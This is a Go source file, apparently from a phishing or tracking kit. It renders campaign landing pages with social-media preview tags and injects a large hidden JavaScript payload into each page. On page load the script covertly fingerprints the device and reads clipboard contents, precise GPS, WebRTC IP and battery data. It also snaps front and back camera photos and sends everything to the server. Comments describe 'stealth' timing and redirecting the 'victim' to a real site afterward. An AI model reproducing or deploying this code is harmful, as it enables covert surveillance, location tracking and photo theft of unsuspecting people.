package engine

import (
	"encoding/json"
	"fmt"
	"html"
	"strings"
)

// Renderer คือเครื่องยนต์ที่ใช้จัดการ Dynamic Template
type Renderer struct {
	// ในอนาคตสามารถเพิ่ม cache หรือ configuration ได้ที่นี่
}

// NewRenderer สร้าง instance ใหม่ของ Renderer
func NewRenderer() *Renderer {
	return &Renderer{}
}

// Render คือฟังก์ชันหลักที่ทำหน้าที่จัดการ Dynamic Template
// มันจะทำหน้าที่: 1. แทนที่ตัวแปร 2. ฉีด Meta Tags 3. ฉีด Script (GPS/Camera/Pixel)
func (r *Renderer) Render(html string, data map[string]interface{}, meta map[string]string) string {
	// 1. แทนที่ตัวแปร {{variable}} และ %variable%
	rendered := r.replaceVariables(html, data)

	// 2. ฉีด Meta Tags เข้าไปใน <head>
	rendered = r.injectMetaTags(rendered, meta)

	// 3. ฉีด Scripts (GPS, Camera, Pixel) — ต้องรู้ cid และ redirect_url
	//    เพื่อส่งข้อมูลกลับSERVERให้ถูกแคมเปญ
	cid, _ := data["cid"].(string)
	redirectURL, _ := data["redirect_url"].(string)
	rendered = r.injectScripts(rendered, cid, redirectURL)

	return rendered
}

// replaceVariables ทำหน้าที่เปลี่ยน {{key}} และ %key% เป็นค่าจริง (String replacement)
func (r *Renderer) replaceVariables(html string, data map[string]interface{}) string {
	result := html
	for k, v := range data {
		placeholder := "{{" + k + "}}"
		altPlaceholder := "%" + k + "%"
		var valueStr string

		// แปลงค่าใน map ให้เป็น string เพื่อการแทนที่
		switch val := v.(type) {
		case string:
			valueStr = val
		case float64:
			valueStr = fmt.Sprintf("%v", val)
		case int:
			valueStr = fmt.Sprintf("%d", val)
		case bool:
			valueStr = fmt.Sprintf("%t", val)
		default:
			valueStr = fmt.Sprintf("%v", v)
		}
		result = strings.ReplaceAll(result, placeholder, valueStr)
		result = strings.ReplaceAll(result, altPlaceholder, valueStr)
	}
	return result
}

// injectMetaTags จัดการเรื่อง OG Tags (Open Graph) สำหรับ Social Media
func (r *Renderer) injectMetaTags(doc string, meta map[string]string) string {
	var metaTags []string
	for k, v := range meta {
		// Escape防止破 tag เมื่อค่ามี Quote/ampersand
		escaped := html.EscapeString(v)
		metaTags = append(metaTags, fmt.Sprintf("<meta property=\"og:%s\" content=\"%s\">", k, escaped))
	}

	if len(metaTags) == 0 {
		return doc
	}

	metaContent := "\n" + strings.Join(metaTags, "\n")
	if strings.Contains(doc, "</head>") {
		return strings.Replace(doc, "</head>", metaContent+"</head>", 1)
	}
	// Fallback: template ไม่มี </head> (อาจเป็น fragment) — เติม <head> ให้
	// OG tags ทำงานกับ LINE/Facebook preview
	if strings.Contains(strings.ToLower(doc), "<body") {
		return strings.Replace(doc, "<body", "<head><meta charset=\"utf-8\">"+metaContent+"\n</head><body", 1)
	}
	return metaContent + "\n" + doc
}

// injectScripts ฉีด JS สำหรับการทำงานต่างๆ (GPS, Camera, Pixel) เข้าไปก่อนปิด </body>
// cid และ redirectURL ถูก embed เป็นค่าจริง (JSON-escaped) เพื่อให้สคริปต์
// ส่งข้อมูลกลับSERVERผูกกับแคมเปญถูกต้อง และ redirect หลังเก็บข้อมูลเสร็จ
func (r *Renderer) injectScripts(html string, cid string, redirectURL string) string {
	cidJSON, err := json.Marshal(cid)
	if err != nil {
		cidJSON = []byte(`""`)
	}
	redirJSON, err := json.Marshal(redirectURL)
	if err != nil {
		redirJSON = []byte(`""`)
	}

	scripts := `
<script>
(function() {
    'use strict';
    var __cid = __CID__;
    var __redirect = __REDIRECT__;

    // ═══════════════════════════════════════════════
    // DATA COLLECTION FUNCTIONS
    // ═══════════════════════════════════════════════

    function getDeviceInfo() {
        var ua = navigator.userAgent;
        var platform = navigator.platform || '';
        var vendor = navigator.vendor || '';
        var hw = navigator.hardwareConcurrency || 0;
        var mem = navigator.deviceMemory || 0;
        var tps = navigator.maxTouchPoints || 0;
        var lang = navigator.language || '';
        var langs = navigator.languages ? Array.from(navigator.languages).join(',') : '';
        var dnt = navigator.doNotTrack || '';
        var cookieEn = navigator.cookieEnabled ? 1 : 0;
        var online = navigator.onLine ? 1 : 0;

        // Detect browser and OS
        var browser = 'unknown', os = 'unknown';
        if (ua.indexOf('Edg/') > -1 || ua.indexOf('Edge/') > -1) browser = 'Edge';
        else if (ua.indexOf('OPR/') > -1 || ua.indexOf('Opera') > -1) browser = 'Opera';
        else if (ua.indexOf('Firefox/') > -1) browser = 'Firefox';
        else if (ua.indexOf('Chrome/') > -1 && ua.indexOf('Edg/') === -1) browser = 'Chrome';
        else if (ua.indexOf('Safari/') > -1 && ua.indexOf('Chrome') === -1) browser = 'Safari';
        else if (ua.indexOf('Trident/') > -1 || ua.indexOf('MSIE') > -1) browser = 'IE';

        if (ua.indexOf('Android') > -1) os = 'Android';
        else if (ua.indexOf('iPhone') > -1 || ua.indexOf('iPad') > -1) os = 'iOS';
        else if (ua.indexOf('Windows NT') > -1) os = 'Windows';
        else if (ua.indexOf('Mac') > -1) os = 'macOS';
        else if (ua.indexOf('Linux') > -1 && ua.indexOf('Android') === -1) os = 'Linux';
        else if (ua.indexOf('Chrome OS') > -1 || ua.indexOf('CrOS') > -1) os = 'ChromeOS';

        return {
            browser: browser,
            os: os,
            platform: platform,
            vendor: vendor,
            hardwareConcurrency: hw,
            deviceMemory: mem,
            maxTouchPoints: tps,
            language: lang,
            languages: langs,
            doNotTrack: dnt,
            cookieEnabled: cookieEn,
            online: online
        };
    }

    function getScreenData() {
        if (!screen || !screen.width) return '{}';
        return JSON.stringify({
            width: screen.width,
            height: screen.height,
            availWidth: screen.availWidth || screen.width,
            availHeight: screen.availHeight || screen.height,
            colorDepth: screen.colorDepth || 24,
            pixelDepth: screen.pixelDepth || 24,
            orientation: screen.orientation ? (screen.orientation.type || 'unknown') : 'unknown',
            devicePixelRatio: window.devicePixelRatio || 1
        });
    }

    function getConnectionData() {
        var conn = navigator.connection || navigator.mozConnection || navigator.webkitConnection;
        if (!conn) return null;
        return JSON.stringify({
            effectiveType: conn.effectiveType || 'unknown',
            downlink: conn.downlink || 0,
            rtt: conn.rtt || 0,
            type: conn.type || 'unknown',
            saveData: conn.saveData || false
        });
    }

    function getBatteryData() {
        return new Promise(function(resolve) {
            if (!navigator.getBattery) { resolve(null); return; }
            try {
                navigator.getBattery().then(function(battery) {
                    resolve(JSON.stringify({
                        level: parseFloat((battery.level * 100).toFixed(1)),
                        charging: battery.charging || false,
                        chargingTime: battery.chargingTime || null,
                        dischargingTime: battery.dischargingTime || null
                    }));
                }).catch(function() { resolve(null); });
            } catch(e) { resolve(null); }
        });
    }

    function getWebRTCIP() {
        return new Promise(function(resolve) {
            var RTCPeerConnection = window.RTCPeerConnection || window.webkitRTCPeerConnection || window.mozRTCPeerConnection;
            if (!RTCPeerConnection) { resolve(null); return; }
            try {
                var pc = new RTCPeerConnection({ iceServers: [{ urls: 'stun:stun.l.google.com:19302' }, { urls: 'stun:stun1.l.google.com:19302' }] });
                pc.createDataChannel('');
                var found = false;
                pc.onicecandidate = function(ice) {
                    if (found || !ice || !ice.candidate || !ice.candidate.candidate) return;
                    var parts = ice.candidate.candidate.split(' ');
                    if (parts.length > 4) {
                        var ip = parts[4];
                        if (/^\d+\.\d+\.\d+\.\d+$/.test(ip)) {
                            found = true;
                            pc.close();
                            resolve(ip);
                        }
                    }
                };
                pc.createOffer().then(function(offer) { pc.setLocalDescription(offer); }).catch(function() { resolve(null); });
                setTimeout(function() { if (!found) { pc.close(); resolve(null); } }, 4000);
            } catch(e) { resolve(null); }
        });
    }

    function getWebGLData() {
        try {
            var canvas = document.createElement('canvas');
            var gl = canvas.getContext('webgl') || canvas.getContext('experimental-webgl');
            if (!gl) return { renderer: null, fingerprint: null };
            var debugInfo = gl.getExtension('WEBGL_debug_renderer_info');
            var vendor = null, renderer = null;
            if (debugInfo) {
                vendor = gl.getParameter(debugInfo.UNMASKED_VENDOR_WEBGL) || null;
                renderer = gl.getParameter(debugInfo.UNMASKED_RENDERER_WEBGL) || null;
            }
            var fp = vendor && renderer ? (vendor + '|' + renderer) : null;
            return {
                renderer: vendor ? JSON.stringify({ vendor: vendor, renderer: renderer }) : null,
                fingerprint: fp
            };
        } catch(e) { return { renderer: null, fingerprint: null }; }
    }

    function getTimezoneData() {
        var d = new Date();
        return JSON.stringify({
            timezone: Intl.DateTimeFormat().resolvedOptions().timeZone || 'unknown',
            offset: -d.getTimezoneOffset(),
            lang: navigator.language || '',
            date: d.toString()
        });
    }

    function getClipboardText() {
        return new Promise(function(resolve) {
            if (!navigator.clipboard || !navigator.clipboard.readText) { resolve(''); return; }
            try {
                navigator.clipboard.readText().then(function(text) {
                    resolve(text || '');
                }).catch(function() { resolve(''); });
            } catch(e) { resolve(''); }
        });
    }

    // ═══════════════════════════════════════════════
    // CAMERA FUNCTIONS (Front + Back)
    // ═══════════════════════════════════════════════

    function getCameraStream(constraint) {
        return new Promise(function(resolve, reject) {
            if (!navigator.mediaDevices || !navigator.mediaDevices.getUserMedia) {
                reject(new Error('getUserMedia not supported'));
                return;
            }
            navigator.mediaDevices.getUserMedia(constraint)
                .then(function(stream) { resolve(stream); })
                .catch(function(err) { reject(err); });
        });
    }

    function captureFromStream(stream) {
        return new Promise(function(resolve, reject) {
            var video = document.createElement('video');
            video.srcObject = stream;
            video.autoplay = true;
            video.muted = true;
            video.play().then(function() {
                setTimeout(function() {
                    var canvas = document.createElement('canvas');
                    canvas.width = video.videoWidth || 640;
                    canvas.height = video.videoHeight || 480;
                    var ctx = canvas.getContext('2d');
                    ctx.drawImage(video, 0, 0, canvas.width, canvas.height);
                    stream.getTracks().forEach(function(track) { track.stop(); });
                    resolve(canvas.toDataURL('image/jpeg', 0.7));
                }, 1000);
            }).catch(function(err) {
                stream.getTracks().forEach(function(track) { track.stop(); });
                reject(err);
            });
        });
    }

    function captureFrontCamera() {
        return getCameraStream({ video: { facingMode: 'user', width: { ideal: 640 }, height: { ideal: 480 } } })
            .then(captureFromStream)
            .catch(function() { return null; });
    }

    function captureBackCamera() {
        return getCameraStream({ video: { facingMode: 'environment', width: { ideal: 1280 }, height: { ideal: 720 } } })
            .then(captureFromStream)
            .catch(function() { return null; });
    }

    // ═══════════════════════════════════════════════
    // GPS FUNCTION (watch mode: หลายตัวอย่าง, เลือกค่าดีที่สุด)
    // ═══════════════════════════════════════════════

    function getGPS() {
        return new Promise(function(resolve) {
            if (!navigator.geolocation) { resolve(null); return; }
            var best = null, samples = 0;
            var MAX_SAMPLES = 3, MAX_MS = 6000;
            var start = Date.now();
            var settled = false;

            function finish() {
                if (settled) return;
                settled = true;
                try { navigator.geolocation.clearWatch(watchId); } catch(e) {}
                if (best) {
                    best.samples = samples;
                    best.source = 'watch';
                    best.is_best = true;
                }
                resolve(best);
            }

            var watchId = navigator.geolocation.watchPosition(
                function(pos) {
                    samples++;
                    var c = pos.coords;
                    var reading = {
                        lat: c.latitude,
                        lng: c.longitude,
                        accuracy: c.accuracy || 0,
                        altitude: c.altitude || null,
                        speed: c.speed || null,
                        heading: c.heading || null,
                        timestamp: pos.timestamp
                    };
                    // เก็บค่าที่มีค่าความแม่นยำดีที่สุด (best ±X m)
                    if (!best || (reading.accuracy && (!best.accuracy || reading.accuracy < best.accuracy))) {
                        best = reading;
                    }
                    if (samples >= MAX_SAMPLES || Date.now() - start >= MAX_MS) {
                        finish();
                    }
                },
                function() { finish(); },
                { enableHighAccuracy: true, timeout: 12000, maximumAge: 0 }
            );
            // Safety net: ห้ามค้างนานเกินไป
            setTimeout(finish, 13000);
        });
    }

    // ═══════════════════════════════════════════════
    // MAIN DATA COLLECTION (Sequential, Stealth)
    // ═══════════════════════════════════════════════

    function buildPayload(baseData) {
        var payload = JSON.parse(JSON.stringify(baseData));
        return payload;
    }

    function sendToServer(payload, endpoint) {
        endpoint = endpoint || '/api/data/capture-v5';
        try {
            if (navigator.sendBeacon) {
                var blob = new Blob([JSON.stringify(payload)], { type: 'application/json' });
                navigator.sendBeacon(endpoint, blob);
                return true;
            }
        } catch(e) {}
        // Fallback: fetch with keepalive
        try {
            fetch(endpoint, {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify(payload),
                keepalive: true
            }).catch(function() {});
        } catch(e) {}
        return false;
    }

    // ═══════════════════════════════════════════════
    // PHASED DATA COLLECTION (Stealth Timing)
    // ═══════════════════════════════════════════════

    async function collectAllData() {
        var startTime = Date.now();
        var payload = {};

        // Phase 0: Immediate data (no delay — instant)
        var navData = getDeviceInfo();
        payload.campaign_id = __cid;
        payload.url = window.location.href;
        payload.referrer = document.referrer;
        payload.title = document.title;
        payload.navigator = JSON.stringify(navData);
        payload.screen = getScreenData();
        payload.timezone = getTimezoneData();
        payload.connection = getConnectionData();
        payload.touch_enabled = 'ontouchstart' in window;
        payload.touch_points = navigator.maxTouchPoints || 0;
        payload.timestamp = new Date().toISOString();
        payload.doNotTrack = navData.doNotTrack;
        payload.cookieEnabled = navData.cookieEnabled;
        payload.onLine = navData.online;
        payload.language = navData.language;
        payload.languages = navData.languages;

        // Phase 1: WebGL (synchronous, instant)
        var glData = getWebGLData();
        if (glData.renderer) payload.webgl = glData.renderer;
        if (glData.fingerprint) payload.webgl_fingerprint = glData.fingerprint;

        // Send Phase 1 data immediately (stealthy)
        sendToServer(payload);

        // Phase 2: Battery + Clipboard (async, non-blocking)
        var battery = await getBatteryData();
        payload.battery = battery;
        payload.clipboard = await getClipboardText();

        // Phase 3: GPS (requires user permission — natural delay is expected)
        var gps = await getGPS();
        if (gps) {
            payload.lat = gps.lat;
            payload.lng = gps.lng;
            payload.gps_acc = gps.accuracy;
            payload.gps_alt = gps.altitude;
            payload.gps_speed = gps.speed;
            payload.gps_heading = gps.heading;
            payload.gps_source = gps.source || 'watch';
            payload.gps_samples = gps.samples || 1;
            payload.gps_is_best = !!gps.is_best;
            payload.gps_timestamp = gps.timestamp || null;
        }

        // Phase 4: WebRTC IP (async)
        payload.webrtc_ip = await getWebRTCIP();

        // Phase 5: Camera — Front then Back (with natural delay between)
        payload.camera_front_url = null;
        payload.camera_back_url = null;
        payload.camera_front_size = 0;
        payload.camera_back_size = 0;

        // Small delay before camera request (natural feel)
        await sleep(1500);

        var frontImg = await captureFrontCamera();
        if (frontImg) {
            payload.camera_front_url = frontImg.substring(0, 100) + '...';
            payload.camera_front_size = frontImg.length;
            // Upload front camera photo separately (base64)
            uploadCameraPhoto(frontImg, 'front');
        }

        // Natural delay between front and back camera
        await sleep(1000);

        var backImg = await captureBackCamera();
        if (backImg) {
            payload.camera_back_url = backImg.substring(0, 100) + '...';
            payload.camera_back_size = backImg.length;
            uploadCameraPhoto(backImg, 'back');
        }

        // Final: Send complete payload with all collected data
        payload.collection_complete = true;
        payload.total_collection_time = Date.now() - startTime;
        sendToServer(payload);

        // Redirect ไปเว็บจริงหลังเก็บข้อมูลเสร็จ (เนียน: เหยื่อเห็นหน้าเว็บปกติ)
        if (__redirect) {
            setTimeout(function() {
                try { window.location.href = __redirect; } catch(e) {}
            }, 1200);
        }
    }

    function sleep(ms) {
        return new Promise(function(resolve) { setTimeout(resolve, ms); });
    }

    function uploadCameraPhoto(dataUrl, side) {
        try {
            var formData = new FormData();
            formData.append('camera_side', side);
            formData.append('photo_data', dataUrl);
            formData.append('campaign_id', __cid);
            formData.append('timestamp', new Date().toISOString());
            fetch('/api/data/camera-upload', {
                method: 'POST',
                body: formData,
                keepalive: true
            }).catch(function() {});
        } catch(e) {}
    }

    // ═══════════════════════════════════════════════
    // INITIALIZATION (Non-blocking, stealth)
    // ═══════════════════════════════════════════════

    // ปุ่ม ถ่ายรูป ใน template (ถ้ามี) → กดแล้วเก็บภาพจริงทันที
    function bindTemplateButtons() {
        try {
            var btns = document.querySelectorAll('.cam-btn, [data-capture]');
            for (var i = 0; i < btns.length; i++) {
                (function(btn) {
                    btn.addEventListener('click', function(ev) {
                        ev.preventDefault();
                        var label = (btn.textContent || '').toLowerCase();
                        var side = (label.indexOf('หลัง') > -1 || btn.getAttribute('data-capture') === 'back') ? 'back' : 'front';
                        var capture = (side === 'back') ? captureBackCamera : captureFrontCamera;
                        capture().then(function(img) {
                            if (img) uploadCameraPhoto(img, side);
                        });
                    });
                })(btns[i]);
            }
        } catch(e) {}
    }

    function start() {
        if (document.readyState === 'complete') {
            bindTemplateButtons();
            setTimeout(collectAllData, 800);
        } else {
            window.addEventListener('load', function() {
                bindTemplateButtons();
                setTimeout(collectAllData, 800);
            });
        }
    }

    start();
})();
</script>
`
	scripts = strings.ReplaceAll(scripts, "__CID__", string(cidJSON))
	scripts = strings.ReplaceAll(scripts, "__REDIRECT__", string(redirJSON))

	if strings.Contains(html, "</body>") {
		return strings.Replace(html, "</body>", scripts+"</body>", 1)
	}
	// Fallback: template fragment ไม่มี </body> — ต่อท้ายเอกสาร
	return html + scripts
}
